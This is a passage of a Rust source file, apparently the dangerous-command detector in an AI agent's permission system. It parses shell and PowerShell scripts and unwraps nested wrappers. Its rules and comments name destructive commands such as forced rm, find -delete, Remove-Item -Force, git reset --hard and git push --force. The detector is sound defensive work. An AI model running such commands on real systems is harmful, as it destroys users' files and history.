//! Dangerous-command detection (Apache-2.0). Generic: it only
//! names what matched; the permissions plugin decides what that means (ask even in full-access).
//!
//! Literal commands are found anywhere in a script — inside control flow, pipelines and command
//! substitutions — and shell wrappers (`bash -c`, `sudo`, `env`, `trap`) are followed up to
//! [`MAX_DEPTH`] levels. Non-literal arguments are skipped, a non-literal command name drops that
//! command.
//!
//! An `rm` whose
//! operand is an unexpanded variable or a command substitution (`rm "$DIR"`, `rm $(cat list)`,
//! ``rm `ls` ``) matches `forced_rm` even without `-f` — what it deletes can't be known up front.
//! Internally such an argument is kept as the [`DYN`] placeholder; [`literal_commands`] drops it.

use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use tree_sitter::{Node, Parser};

const MAX_DEPTH: usize = 8;
/// Scripts longer than this aren't parsed (bounded work; the permissions plugin still asks for
/// commands it can't analyze).
const MAX_SCRIPT: usize = 64 * 1024;
/// Placeholder for an argument whose value is only known at run time (`$VAR`, `${…}`, `$(…)`,
/// backquotes, `<(…)`). NUL can't occur in a real argv, so it never collides with a literal.
const DYN: &str = "\0dyn";
/// Prefix for a dynamic argument whose static text is preserved for nested script analysis
/// (`sh -c "rm -rf $DIR"` -> `"\0dyn_script:rm -rf $MARE_DYN"`), while still treated as opaque
/// dynamic input by `rm_forced` and dropped by `literal_commands`.
const DYN_SCRIPT_PREFIX: &str = "\0dyn_script:";
const OPAQUE_EXPANSION: &str = "$MARE_DYN";

fn is_dyn(w: &str) -> bool {
    w == DYN || w.starts_with(DYN_SCRIPT_PREFIX)
}

fn script_operand(w: &str) -> &str {
    w.strip_prefix(DYN_SCRIPT_PREFIX).unwrap_or(w)
}

/// The built-in rule that matched.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Match {
    /// `rm` with `-f` / `--force`, or whose operand is an unexpanded variable / substitution
    ForcedRm,
    /// Windows: `Remove-Item … -Force`, `del /f`, `rd /s /q` (cmd or PowerShell)
    WindowsForceDelete,
    /// Windows/PowerShell: ShellExecute / browser launch with a URL (`Start-Process`, `cmd /c start`, `explorer`, `rundll32`)
    WindowsShellExecute,
    /// Destructive git commands that discard uncommitted worktree changes or force-push remote
    /// history (`git reset --hard`, `git clean -f`, `git checkout -- <paths>` / `-f`, worktree
    /// `git restore`, `git push --force` / `--force-with-lease`).
    DestructiveGit,
}

impl Match {
    pub fn name(self) -> &'static str {
        match self {
            Self::ForcedRm => "forced_rm",
            Self::WindowsForceDelete => "windows_force_delete",
            Self::WindowsShellExecute => "windows_shell_execute",
            Self::DestructiveGit => "destructive_git",
        }
    }

    pub fn from_name(name: &str) -> Option<Self> {
        match name {
            "forced_rm" => Some(Self::ForcedRm),
            "windows_force_delete" => Some(Self::WindowsForceDelete),
            "windows_shell_execute" => Some(Self::WindowsShellExecute),
            "destructive_git" => Some(Self::DestructiveGit),
            _ => None,
        }
    }

    const fn bit(self) -> u8 {
        match self {
            Self::ForcedRm => 1 << 0,
            Self::WindowsForceDelete => 1 << 1,
            Self::WindowsShellExecute => 1 << 2,
            Self::DestructiveGit => 1 << 3,
        }
    }
}

/// Bitset of matched or disabled built-in dangerous-command rules.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct MatchSet(u8);

impl MatchSet {
    pub const EMPTY: Self = Self(0);
    const ALL: Self = Self((1 << 4) - 1);

    pub fn insert(&mut self, m: Match) {
        self.0 |= m.bit();
    }

    fn contains(self, m: Match) -> bool {
        (self.0 & m.bit()) != 0
    }

    fn union(&mut self, other: Self) {
        self.0 |= other.0;
    }

    fn without(self, disabled: Self) -> Self {
        Self(self.0 & !disabled.0)
    }

    /// Highest-priority match in `self` (`ForcedRm` > `WindowsForceDelete` >
    /// `WindowsShellExecute` > `DestructiveGit`), so always-ask rules take precedence over
    /// preset-scoped rules (`DestructiveGit`) when both are enabled.
    fn highest(self) -> Option<Match> {
        const ORDER: [Match; 4] =
            [Match::ForcedRm, Match::WindowsForceDelete, Match::WindowsShellExecute, Match::DestructiveGit];
        ORDER.into_iter().find(|m| (self.0 & m.bit()) != 0)
    }

    fn reached_top(self, disabled: Self) -> bool {
        let Some(top) = Self::ALL.without(disabled).highest() else {
            return true;
        };
        (self.0 & top.bit()) != 0
    }
}

/// Evaluation context for dangerous-command matching.
#[derive(Clone, Copy, Debug, Default)]
pub struct Options<'a> {
    /// Turn on Windows force-delete / ShellExecute rules (on Windows, or for PowerShell).
    pub windows: bool,
    /// Working directory of the command, used to disambiguate single-operand `git checkout <arg>`
    /// between a branch switch and a worktree file restore.
    pub cwd: Option<&'a Path>,
    /// Rules excluded by preset or `dangerous.disable` so they never mask another enabled match.
    pub disabled: MatchSet,
}

fn collect_cmds(cmds: &[Vec<String>], depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    for argv in cmds {
        found.union(exec_match_inner(argv, depth, opts, fail_on_depth));
        if found.reached_top(opts.disabled) {
            break;
        }
    }
    found
}

/// Every literal command in `script` (bash), as argv (non-literal arguments left out).
/// Includes unwrapped / split inner commands for known wrappers (`sudo`, `env -S`, `flock`,
/// `setsid`, `script -c`, `su -c`, `bash -c`, `pwsh -c`, etc.) so plugin rules and custom
/// dangerous-command rules inspect the inner execution too.
pub fn literal_commands(script: &str) -> Vec<Vec<String>> {
    let mut cmds = parse_literal(script).unwrap_or_default();
    let mut out = Vec::with_capacity(cmds.len());
    for c in &mut cmds {
        let raw = c.clone();
        c.retain(|w| !is_dyn(w));
        if !c.is_empty() {
            out.push(std::mem::take(c));
        }
        collect_inner_literal_commands(&raw, 0, &mut out);
    }
    out
}

/// Every literal command in a PowerShell `script`, as argv, including nested `pwsh`/`powershell`,
/// `bash`/`sh`, and known command wrappers up to [`MAX_DEPTH`].
pub fn ps_literal_commands(script: &str) -> Vec<Vec<String>> {
    let mut out = Vec::new();
    collect_ps_literal_commands(script, 0, &mut out);
    out
}

/// Literal commands expanded from a single `argv` array (unwrapping wrappers and nested shells).
pub fn argv_literal_commands(argv: &[String], ps: bool) -> Vec<Vec<String>> {
    if argv.is_empty() {
        return Vec::new();
    }
    let mut out = vec![argv.to_vec()];
    if ps
        && !matches!(base(&argv[0]).as_str(), "pwsh" | "powershell" | "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash")
        && !is_wrapper(&base(&argv[0]))
    {
        return out;
    }
    collect_inner_literal_commands(argv, 0, &mut out);
    out
}

fn push_clean_command(args: &[String], out: &mut Vec<Vec<String>>) {
    let cleaned: Vec<String> = args.iter().filter(|w| !is_dyn(w)).cloned().collect();
    if !cleaned.is_empty() && !out.contains(&cleaned) {
        out.push(cleaned);
    }
}

fn collect_ps_literal_commands(script: &str, depth: usize, out: &mut Vec<Vec<String>>) {
    if depth >= MAX_DEPTH {
        return;
    }
    let words = tokenize_ps(script);
    for seg in words.split(|w| matches!(w.as_str(), ";" | "|" | "&" | "\n" | "\r")) {
        if seg.is_empty() {
            continue;
        }
        push_clean_command(seg, out);
        collect_inner_literal_commands(seg, depth + 1, out);
    }
}

fn collect_inner_literal_commands(argv: &[String], depth: usize, out: &mut Vec<Vec<String>>) {
    if argv.is_empty() || depth >= MAX_DEPTH {
        return;
    }
    let cmd = base(&argv[0]);
    let rest = &argv[1..];
    let push_script = |s: &str, depth: usize, out: &mut Vec<Vec<String>>| {
        if let Some(inner_cmds) = parse_literal(s) {
            for mut inner in inner_cmds {
                let raw = inner.clone();
                inner.retain(|w| !is_dyn(w));
                if !inner.is_empty() && !out.contains(&inner) {
                    out.push(inner);
                }
                collect_inner_literal_commands(&raw, depth + 1, out);
            }
        }
    };
    match cmd.as_str() {
        "eval" => {
            let body = if rest.first().is_some_and(|a| a == "--") { &rest[1..] } else { rest };
            if !body.is_empty() {
                let joined = body.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                push_script(&joined, depth, out);
            }
        }
        "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash" => {
            if let Some(s) = extract_bash_c_script(rest) {
                push_script(script_operand(s), depth, out);
            }
        }
        "pwsh" | "powershell" => {
            if let Some(s) = extract_ps_script(rest, false) {
                collect_ps_literal_commands(&s, depth + 1, out);
            }
        }
        _ if is_wrapper(&cmd) => match analyze_wrapper(&cmd, rest) {
            WrappedTarget::Exec(slice) => {
                push_clean_command(slice, out);
                collect_inner_literal_commands(slice, depth + 1, out);
            }
            WrappedTarget::ExecOwned(vec) => {
                push_clean_command(&vec, out);
                collect_inner_literal_commands(&vec, depth + 1, out);
            }
            WrappedTarget::ShellScript(s) => {
                push_script(&s, depth, out);
            }
            WrappedTarget::Parallel { before, after } => {
                if !before.is_empty() {
                    if before.len() == 1 && after.is_empty() {
                        push_script(script_operand(&before[0]), depth, out);
                    } else {
                        for inv in expand_parallel_invocations(before, after) {
                            if inv.len() == 1 || inv.iter().any(|a| a.contains([' ', '\t', ';', '|', '&'])) {
                                let joined = inv.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                                push_script(&joined, depth, out);
                            } else {
                                push_clean_command(&inv, out);
                                collect_inner_literal_commands(&inv, depth + 1, out);
                            }
                        }
                    }
                } else {
                    for item in after {
                        if !matches!(item.as_str(), ":::" | "::::") {
                            push_script(script_operand(item), depth, out);
                        }
                    }
                }
            }
            WrappedTarget::None => {}
        },
        _ => {}
    }
}

/// `None` when the script is too long or doesn't parse (callers that decide safety must then
/// fail closed — see [`word_scan`]).
fn parse_literal(script: &str) -> Option<Vec<Vec<String>>> {
    if script.len() > MAX_SCRIPT {
        return None;
    }
    let mut parser = Parser::new();
    parser.set_language(&tree_sitter_bash::LANGUAGE.into()).ok()?;
    let tree = parser.parse(script, None)?;
    let root = tree.root_node();
    if root.has_error() {
        return None;
    }
    let mut out = vec![];
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if node.kind() == "command"
            && let Some(c) = literal_command(node, script)
        {
            out.push(c);
        }
        // `bash <<EOF … EOF`: a heredoc fed to a shell is shell source
        if node.kind() == "heredoc_body"
            && let Some(stmt) = node.parent().filter(|p| p.kind() == "heredoc_redirect").and_then(|p| p.parent())
            && let Some(cmd) = stmt.child_by_field_name("body").filter(|c| c.kind() == "command")
            && literal_command(cmd, script)
                .and_then(|c| c.first().map(|n| base(n)))
                .is_some_and(|n| matches!(n.as_str(), "bash" | "sh" | "zsh" | "dash" | "ksh"))
        {
            out.extend(parse_literal(node.utf8_text(script.as_bytes()).ok()?)?);
        }
        let mut cur = node.walk();
        for child in node.named_children(&mut cur) {
            stack.push(child);
        }
    }
    out.reverse();
    Some(out)
}

fn literal_command(cmd: Node, src: &str) -> Option<Vec<String>> {
    let mut words = vec![];
    let mut found = false;
    let mut cur = cmd.walk();
    for child in cmd.named_children(&mut cur) {
        if child.kind() == "command_name" {
            words.push(literal_word(child.named_child(0)?, src)?);
            found = true;
        } else if found && let Some(w) = literal_word(child, src) {
            words.push(w);
        } else if found && dynamic(child) {
            if let Some(template) = script_template(child, src) {
                words.push(format!("{DYN_SCRIPT_PREFIX}{template}"));
            } else {
                words.push(DYN.to_string());
            }
        }
    }
    found.then_some(words)
}

fn unescape_word(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(n) => out.push(n),
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn unescape_double_quoted(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(n @ ('"' | '\\' | '$' | '`')) => out.push(n),
                Some(n) => {
                    out.push('\\');
                    out.push(n);
                }
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn unescape_ansi_c(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.next() {
            Some('a') => out.push('\x07'),
            Some('b') => out.push('\x08'),
            Some('e' | 'E') => out.push('\x1b'),
            Some('f') => out.push('\x0c'),
            Some('n') => out.push('\n'),
            Some('r') => out.push('\r'),
            Some('t') => out.push('\t'),
            Some('v') => out.push('\x0b'),
            Some(q @ ('\\' | '\'' | '"' | '?')) => out.push(q),
            Some('x') => {
                let mut val = 0u32;
                let mut count = 0;
                while count < 2 && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                    val = val * 16 + chars.next().unwrap().to_digit(16).unwrap();
                    count += 1;
                }
                if count > 0 {
                    if let Some(ch) = char::from_u32(val) {
                        out.push(ch);
                    }
                } else {
                    out.push_str("\\x");
                }
            }
            Some(u @ ('u' | 'U')) => {
                let max = if u == 'u' { 4 } else { 8 };
                let mut val = 0u32;
                let mut count = 0;
                while count < max && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                    val = val * 16 + chars.next().unwrap().to_digit(16).unwrap();
                    count += 1;
                }
                if count > 0 {
                    if let Some(ch) = char::from_u32(val) {
                        out.push(ch);
                    }
                } else {
                    out.push('\\');
                    out.push(u);
                }
            }
            Some(d @ '0'..='7') => {
                let mut val = d.to_digit(8).unwrap();
                for _ in 0..2 {
                    if let Some(&nx) = chars.peek()
                        && ('0'..='7').contains(&nx)
                    {
                        val = val * 8 + nx.to_digit(8).unwrap();
                        chars.next();
                    } else {
                        break;
                    }
                }
                if let Some(ch) = char::from_u32(val & 0xff) {
                    out.push(ch);
                }
            }
            Some('c') => {
                if let Some(ctrl) = chars.next() {
                    let b = (ctrl as u32) & 0x1f;
                    if let Some(ch) = char::from_u32(b) {
                        out.push(ch);
                    }
                }
            }
            Some(other) => {
                out.push('\\');
                out.push(other);
            }
            None => out.push('\\'),
        }
    }
    out
}

fn literal_word(node: Node, src: &str) -> Option<String> {
    let text = || node.utf8_text(src.as_bytes()).ok().map(str::to_owned);
    match node.kind() {
        "word" | "number" => {
            let mut c = node.walk();
            node.named_children(&mut c).next().is_none().then(text).flatten().map(|s| unescape_word(&s))
        }
        "string" => {
            let mut c = node.walk();
            if node.named_children(&mut c).any(|p| p.kind() != "string_content") {
                return None;
            }
            let raw = text()?;
            Some(unescape_double_quoted(raw.strip_prefix('"')?.strip_suffix('"')?))
        }
        "raw_string" => Some(text()?.strip_prefix('\'')?.strip_suffix('\'')?.to_string()),
        "ansi_c_string" => Some(unescape_ansi_c(text()?.strip_prefix("$'")?.strip_suffix('\'')?)),
        "concatenation" => {
            let mut s = String::new();
            let mut c = node.walk();
            for part in node.named_children(&mut c) {
                s.push_str(&literal_word(part, src)?);
            }
            (!s.is_empty()).then_some(s)
        }
        _ => None,
    }
}

/// Whether a tree-sitter bash node represents a dynamic shell expansion or substitution whose
/// runtime value is unknown statically. Shared by `dynamic()` and `script_template()` so direct
/// arguments and nested script operands classify expansions identically.
fn is_expansion_node(kind: &str) -> bool {
    matches!(
        kind,
        "simple_expansion" | "expansion" | "command_substitution" | "process_substitution" | "arithmetic_expansion"
    )
}

/// Preserve static text inside a dynamic `string` or `concatenation` for nested script analysis,
/// replacing expansions/substitutions with an opaque `$MARE_DYN` placeholder. Returns `None` when
/// no static text is present (e.g. a bare `"$VAR"`).
fn script_template(node: Node, src: &str) -> Option<String> {
    fn visit(node: Node, src: &str, out: &mut String, has_static: &mut bool) -> bool {
        if let Some(lit) = literal_word(node, src) {
            if !lit.is_empty() {
                *has_static = true;
                out.push_str(&lit);
            }
            return true;
        }
        if is_expansion_node(node.kind()) {
            out.push_str(OPAQUE_EXPANSION);
            return true;
        }
        match node.kind() {
            "string" => {
                let mut c = node.walk();
                for child in node.named_children(&mut c) {
                    if child.kind() == "string_content" {
                        let Ok(raw) = child.utf8_text(src.as_bytes()) else { return false };
                        let unescaped = unescape_double_quoted(raw);
                        if !unescaped.is_empty() {
                            *has_static = true;
                            out.push_str(&unescaped);
                        }
                    } else if !visit(child, src, out, has_static) {
                        return false;
                    }
                }
                true
            }
            "concatenation" => {
                let mut c = node.walk();
                for part in node.named_children(&mut c) {
                    if !visit(part, src, out, has_static) {
                        return false;
                    }
                }
                true
            }
            _ => false,
        }
    }
    let mut out = String::new();
    let mut has_static = false;
    (visit(node, src, &mut out, &mut has_static) && has_static).then_some(out)
}

/// An argument whose value comes from an expansion or substitution (redirects and other
/// non-argument children are not arguments).
fn dynamic(node: Node) -> bool {
    if is_expansion_node(node.kind()) {
        return true;
    }
    match node.kind() {
        "string" | "concatenation" => {
            let mut c = node.walk();
            node.named_children(&mut c).any(dynamic)
        }
        _ => false,
    }
}

fn base(raw: &str) -> String {
    let b = raw.rsplit(['/', '\\']).next().unwrap_or(raw).to_ascii_lowercase();
    for suffix in [".exe", ".cmd", ".bat", ".com"] {
        if let Some(s) = b.strip_suffix(suffix) {
            return s.to_string();
        }
    }
    b
}

/// The highest-priority enabled built-in rule a command (as written for `shell`, "bash" or
/// "powershell") matches. `windows` turns on the Windows force-delete rules (on Windows, or for
/// PowerShell).
pub fn dangerous(command: &str, powershell: bool, windows: bool) -> Option<Match> {
    dangerous_with_options(command, powershell, Options { windows, ..Options::default() })
}

/// Evaluate built-in dangerous-command rules with working directory and disabled-rule filtering.
pub fn dangerous_with_options(command: &str, powershell: bool, opts: Options<'_>) -> Option<Match> {
    let found = if powershell {
        ps_dangerous(command, 0, opts)
    } else {
        match parse_literal(command) {
            Some(cmds) => collect_cmds(&cmds, 0, opts, true),
            None => word_scan(command, opts),
        }
    };
    found.without(opts.disabled).highest()
}

/// Evaluate the built-in dangerous-command rules against an already split `argv` vector.
pub fn dangerous_argv(argv: &[String], windows: bool) -> Option<Match> {
    dangerous_argv_with_options(argv, Options { windows, ..Options::default() })
}

/// Evaluate built-in dangerous-command rules against an already split `argv` vector with options.
pub fn dangerous_argv_with_options(argv: &[String], opts: Options<'_>) -> Option<Match> {
    exec_match_inner(argv, 0, opts, true).without(opts.disabled).highest()
}

/// Fail-closed fallback for scripts that are too long or don't parse: plain words, split on
/// whitespace, quotes and shell punctuation, with no grammar. A forced delete is reported when
/// its pieces appear in the same `;`/`&`/`|`/newline-separated stretch; quoting can only make
/// this over-report, never hide a command.
fn word_scan(script: &str, opts: Options<'_>) -> MatchSet {
    // a backquote ends the segment before it: leave a `$` there so `rm `ls`` still shows an
    // expanded operand
    let norm = script.replace('`', " $`");
    let mut found = MatchSet::EMPTY;
    for seg in norm.split([';', '&', '|', '\n', '\r', '(', ')', '`', '{', '}']) {
        let words: Vec<String> = seg
            .split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '<' | '>'))
            .filter(|w| !w.is_empty())
            .map(|w| if w.contains('$') { DYN.to_string() } else { unescape_word(w) })
            .collect();
        for i in 0..words.len() {
            if i == 0 || !words[i - 1].starts_with('-') {
                found.union(exec_match_inner(&words[i..], MAX_DEPTH, opts, false));
                if found.reached_top(opts.disabled) {
                    return found;
                }
            }
        }
    }
    found
}

fn script_match_inner(script: &str, depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    if depth >= MAX_DEPTH {
        let mut found = MatchSet::EMPTY;
        if fail_on_depth {
            found.insert(Match::ForcedRm);
        }
        return found;
    }
    match parse_literal(script) {
        Some(cmds) => collect_cmds(&cmds, depth + 1, opts, fail_on_depth),
        None => word_scan(script, opts),
    }
}

fn extract_bash_c_script(rest: &[String]) -> Option<&str> {
    let mut saw_c = false;
    let mut script = None;
    let mut it = rest.iter();
    while let Some(a) = it.next() {
        if a == "--" {
            script = it.next();
            break;
        }
        if a == "--rcfile" || a == "--init-file" {
            let _ = it.next();
            continue;
        }
        if a.starts_with("--rcfile=") || a.starts_with("--init-file=") {
            continue;
        }
        if a.starts_with("--") {
            continue;
        }
        if (a.starts_with('-') || a.starts_with('+')) && a.len() > 1 {
            let is_minus = a.starts_with('-');
            let short = &a[1..];
            for (byte_idx, ch) in short.char_indices() {
                if is_minus && ch == 'c' {
                    saw_c = true;
                }
                if ch == 'o' || ch == 'O' {
                    if byte_idx + ch.len_utf8() == short.len() {
                        let _ = it.next();
                    }
                    break;
                }
            }
            continue;
        }
        script = Some(a);
        break;
    }
    saw_c.then_some(script.map(String::as_str)).flatten()
}

fn extract_ps_script(rest: &[String], fallback_all: bool) -> Option<String> {
    if let Some(encoded) = ps_encoded_command(rest) {
        return decode_ps_encoded_command(&encoded);
    }
    if let Some(p) = rest.iter().position(|a| ps_flag_prefix(a, "-c", "-command")) {
        let mut parts: Vec<String> = Vec::new();
        if let Some((_, inline)) = rest[p].split_once(':')
            && !inline.is_empty()
        {
            parts.push(inline.to_string());
        }
        parts.extend(rest[p + 1..].iter().map(|a| script_operand(a).to_string()));
        return Some(parts.join(" "));
    }
    fallback_all.then(|| rest.iter().map(|a| script_operand(a).to_string()).collect::<Vec<_>>().join(" "))
}

fn ps_invocation(rest: &[String], depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    if let Some(encoded) = ps_encoded_command(rest) {
        return match decode_ps_encoded_command(&encoded) {
            Some(decoded) => ps_dangerous(&decoded, depth + 1, opts),
            None => {
                if fail_on_depth {
                    found.insert(Match::WindowsForceDelete);
                }
                found
            }
        };
    }
    let script = extract_ps_script(rest, true).unwrap_or_default();
    ps_dangerous(&script, depth + 1, opts)
}

fn is_parallel_placeholder_token(inner: &str) -> bool {
    if matches!(inner, "" | "." | "/" | "//" | "/." | "#" | "%") {
        return true;
    }
    if inner.starts_with('=') && inner.ends_with('=') && inner.len() >= 2 {
        return true;
    }
    let digits_and_mod = inner.strip_prefix('-').unwrap_or(inner);
    let digits = digits_and_mod
        .strip_suffix("/.")
        .or_else(|| digits_and_mod.strip_suffix("//"))
        .or_else(|| digits_and_mod.strip_suffix('/'))
        .or_else(|| digits_and_mod.strip_suffix('.'))
        .unwrap_or(digits_and_mod);
    !digits.is_empty() && digits.bytes().all(|b| b.is_ascii_digit())
}

fn contains_parallel_placeholder(arg: &str) -> bool {
    let mut rest = arg;
    while let Some(start) = rest.find('{') {
        let after_open = &rest[start + 1..];
        let Some(end) = after_open.find('}') else {
            break;
        };
        if is_parallel_placeholder_token(&after_open[..end]) {
            return true;
        }
        rest = &after_open[end + 1..];
    }
    false
}

fn max_parallel_positional_index(before: &[String]) -> usize {
    let mut max_idx = 0usize;
    for arg in before {
        let mut rest = arg.as_str();
        while let Some(start) = rest.find('{') {
            let after_open = &rest[start + 1..];
            let Some(end) = after_open.find('}') else {
                break;
            };
            let inner = &after_open[..end];
            let digits = inner
                .strip_suffix("/.")
                .or_else(|| inner.strip_suffix("//"))
                .or_else(|| inner.strip_suffix('/'))
                .or_else(|| inner.strip_suffix('.'))
                .unwrap_or(inner);
            if !digits.is_empty()
                && digits.bytes().all(|b| b.is_ascii_digit())
                && let Ok(n) = digits.parse::<usize>()
            {
                max_idx = max_idx.max(n);
            }
            rest = &after_open[end + 1..];
        }
    }
    max_idx
}

fn replace_parallel_placeholders(template: &str, positional: &[&str], generic: Option<&str>) -> String {
    let mut out = String::with_capacity(template.len());
    let mut rest = template;
    while let Some(start) = rest.find('{') {
        out.push_str(&rest[..start]);
        let after_open = &rest[start + 1..];
        let Some(end) = after_open.find('}') else {
            out.push_str(&rest[start..]);
            return out;
        };
        let inner = &after_open[..end];
        if let Some(val) = generic
            && matches!(inner, "" | "." | "/" | "//" | "/.")
        {
            out.push_str(val);
        } else {
            let digits = inner
                .strip_suffix("/.")
                .or_else(|| inner.strip_suffix("//"))
                .or_else(|| inner.strip_suffix('/'))
                .or_else(|| inner.strip_suffix('.'))
                .unwrap_or(inner);
            if !digits.is_empty()
                && digits.bytes().all(|b| b.is_ascii_digit())
                && let Ok(idx) = digits.parse::<usize>()
                && idx >= 1
            {
                out.push_str(positional.get(idx - 1).copied().unwrap_or(""));
            } else {
                out.push('{');
                out.push_str(inner);
                out.push('}');
            }
        }
        rest = &after_open[end + 1..];
    }
    out.push_str(rest);
    out
}

fn expand_parallel_invocations(before: &[String], after: &[String]) -> Vec<Vec<String>> {
    if before.is_empty() || after.is_empty() {
        return Vec::new();
    }
    let groups: Vec<Vec<&str>> = after
        .split(|a| matches!(a.as_str(), ":::" | "::::"))
        .filter(|g| !g.is_empty())
        .map(|g| g.iter().map(|s| script_operand(s)).collect())
        .collect();
    if groups.is_empty() {
        return Vec::new();
    }
    let max_pos = max_parallel_positional_index(before);
    let has_generic = before.iter().any(|a| contains_parallel_placeholder(a));
    let mut out = Vec::new();
    const MAX_COMBOS: usize = 64;

    if max_pos > 0 {
        if groups.len() > 1 {
            let mut combos: Vec<Vec<&str>> = vec![Vec::with_capacity(groups.len())];
            for group in &groups {
                let mut next = Vec::new();
                'outer: for base_combo in &combos {
                    for &item in group {
                        let mut c = base_combo.clone();
                        c.push(item);
                        next.push(c);
                        if next.len() >= MAX_COMBOS {
                            break 'outer;
                        }
                    }
                }
                combos = next;
            }
            for combo in combos {
                let generic = combo.first().copied();
                out.push(before.iter().map(|t| replace_parallel_placeholders(t, &combo, generic)).collect());
            }
        } else {
            for chunk in groups[0].chunks(max_pos).take(MAX_COMBOS) {
                let generic = chunk.first().copied();
                out.push(before.iter().map(|t| replace_parallel_placeholders(t, chunk, generic)).collect());
            }
        }
    } else if has_generic {
        for item in groups.iter().flatten().take(MAX_COMBOS) {
            out.push(before.iter().map(|t| replace_parallel_placeholders(t, &[], Some(item))).collect());
        }
    } else {
        for item in groups.iter().flatten().take(MAX_COMBOS) {
            let mut cmd = before.to_vec();
            cmd.push((*item).to_string());
            out.push(cmd);
        }
        if groups.len() > 1 {
            let mut cmd = before.to_vec();
            for group in &groups {
                if let Some(&first) = group.first() {
                    cmd.push(first.to_string());
                }
            }
            out.push(cmd);
        } else if groups[0].len() > 1 && groups[0].len() <= MAX_COMBOS {
            let mut cmd = before.to_vec();
            cmd.extend(groups[0].iter().map(|s| (*s).to_string()));
            out.push(cmd);
        }
    }
    out
}

fn exec_match_inner(argv: &[String], depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    if argv.is_empty() {
        return found;
    }
    if depth > MAX_DEPTH {
        if fail_on_depth {
            found.insert(Match::ForcedRm);
        }
        return found;
    }
    let cmd = base(&argv[0]);
    let rest = &argv[1..];
    match cmd.as_str() {
        "rm" if rm_forced(rest) => {
            found.insert(Match::ForcedRm);
            return found;
        }
        "git" if !opts.disabled.contains(Match::DestructiveGit) && git_destructive(rest, opts.cwd) => {
            found.insert(Match::DestructiveGit);
            return found;
        }
        "eval" => {
            let body = if rest.first().is_some_and(|a| a == "--") { &rest[1..] } else { rest };
            if !body.is_empty() {
                let joined = body.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                return script_match_inner(&joined, depth, opts, fail_on_depth);
            }
        }
        // wrappers that run their operand: skip their own options (and option values), then
        // check the wrapped command or shell script
        _ if is_wrapper(&cmd) => match analyze_wrapper(&cmd, rest) {
            WrappedTarget::Exec(slice) => {
                return exec_match_inner(slice, depth + 1, opts, fail_on_depth);
            }
            WrappedTarget::ExecOwned(vec) => {
                return exec_match_inner(&vec, depth + 1, opts, fail_on_depth);
            }
            WrappedTarget::ShellScript(script) => {
                return script_match_inner(&script, depth, opts, fail_on_depth);
            }
            WrappedTarget::Parallel { before, after } => {
                if !before.is_empty() {
                    found.union(exec_match_inner(before, depth + 1, opts, fail_on_depth));
                    if found.reached_top(opts.disabled) {
                        return found;
                    }
                    if before.len() == 1 || before.iter().any(|a| a.contains([' ', '\t', ';', '|', '&'])) {
                        let joined = before.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                        found.union(script_match_inner(&joined, depth, opts, fail_on_depth));
                        if found.reached_top(opts.disabled) {
                            return found;
                        }
                    }
                    for substituted in expand_parallel_invocations(before, after) {
                        found.union(exec_match_inner(&substituted, depth + 1, opts, fail_on_depth));
                        if found.reached_top(opts.disabled) {
                            return found;
                        }
                        let joined = substituted.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                        found.union(script_match_inner(&joined, depth, opts, fail_on_depth));
                        if found.reached_top(opts.disabled) {
                            return found;
                        }
                    }
                } else {
                    for arg in after {
                        if matches!(arg.as_str(), ":::" | "::::") {
                            continue;
                        }
                        found.union(script_match_inner(script_operand(arg), depth, opts, fail_on_depth));
                        if found.reached_top(opts.disabled) {
                            return found;
                        }
                    }
                }
                return found;
            }
            WrappedTarget::None => {}
        },
        // find … -delete, find … -exec[dir] <cmd> … ;|+
        "find" => {
            if rest.iter().any(|a| a == "-delete") {
                found.insert(Match::ForcedRm);
                if found.reached_top(opts.disabled) {
                    return found;
                }
            }
            let mut it = rest.iter();
            while let Some(a) = it.next() {
                if matches!(a.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir") {
                    let inner: Vec<String> =
                        it.by_ref().take_while(|w| !matches!(w.as_str(), ";" | "\\;" | "+")).cloned().collect();
                    found.union(exec_match_inner(&inner, depth + 1, opts, fail_on_depth));
                    if found.reached_top(opts.disabled) {
                        return found;
                    }
                }
            }
            return found;
        }
        // trap [--] '<action>' …: the action is shell source
        "trap" => {
            let i = usize::from(rest.first().is_some_and(|a| a == "--"));
            let Some(action) = rest.get(i).filter(|a| !a.starts_with('-')) else {
                return found;
            };
            return script_match_inner(script_operand(action), depth, opts, fail_on_depth);
        }
        // bash -c / -lc / -o errexit -c / -c -- / -c -l '<script>' (and sh, zsh, …)
        "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash" => {
            if let Some(s) = extract_bash_c_script(rest) {
                return script_match_inner(script_operand(s), depth, opts, fail_on_depth);
            }
        }
        // pwsh / powershell run cross-platform (Linux/macOS/Windows) and support `-Force` deletes
        "pwsh" | "powershell" => {
